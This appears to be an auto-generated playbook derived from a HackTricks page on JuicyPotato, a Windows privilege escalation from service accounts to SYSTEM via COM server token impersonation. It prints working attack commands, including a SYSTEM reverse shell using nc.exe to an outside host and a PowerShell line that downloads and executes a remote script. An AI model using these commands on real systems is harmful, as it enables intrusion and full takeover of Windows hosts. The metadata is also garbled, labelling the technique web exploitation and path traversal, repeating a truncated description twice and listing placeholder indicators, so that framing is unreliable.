# JuicyPotato

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0A0C7783AE199828`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/windows-local-privilege-escalation/juicypotato.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/juicypotato.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

From juicy-potato Readme: RottenPotatoNG and its variants leverages the privilege escalation chain based on BITS.aspx) service having the MiTM listener on 127.0.0.1:6666 and when you have SeImpersonate or SeAssignPrimaryToken privileges. During a Windows build review we found a setup where BITS was intentionally disabled and port 6666 was taken. We decided to weaponize RottenPotatoNG: Say hello to Juicy Potato. For the theory, see Rotten Potato - Privilege Escalation from Service Accounts to SYSTEM and follow the chain of links and references. We discovered that, other than BITS there are a several COM servers we can abuse. They just need to: 1. be instantiable by the current user, normally a “service user” which has impersonation privileges 2. implement the IMarshal interface 3. run as an elevated user (SYSTEM, Administrator, …) After some testing we obtained and tested an extensive lis

## Concept

From juicy-potato Readme: RottenPotatoNG and its variants leverages the privilege escalation chain based on BITS.aspx) service having the MiTM listener on 127.0.0.1:6666 and when you have SeImpersonate or SeAssignPrimaryToken privileges. During a Windows build review we found a setup where BITS was intentionally disabled and port 6666 was taken. We decided to weaponize RottenPotatoNG: Say hello to Juicy Potato. For the theory, see Rotten Potato - Privilege Escalation from Service Accounts to SYSTEM and follow the chain of links and references. We discovered that, other than BITS there are a several COM servers we can abuse. They just need to: 1. be instantiable by the current user, normally a “service user” which has impersonation privileges 2. implement the IMarshal interface 3. run as an elevated user (SYSTEM, Administrator, …) After some testing we obtained and tested an extensive lis

## Objective

Reproduce the documented solution for JuicyPotato and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

netcat

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call:  CreateProcessWithTokenW,  CreateProcessAsUser,  try both
-p : program to launch
-l : COM server listen port

Optional args:
-m : COM server listen address (default 127.0.0.1)
-a : command line argument to pass to program (default NULL)
-k : RPC server ip address (default 127.0.0.1)
-n : RPC server listen port (default 135)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe {target_ip} 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://{target_ip}:8080/ipst.ps1')" -t *

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/windows-local-privilege-escalation/juicypotato.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/juicypotato.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
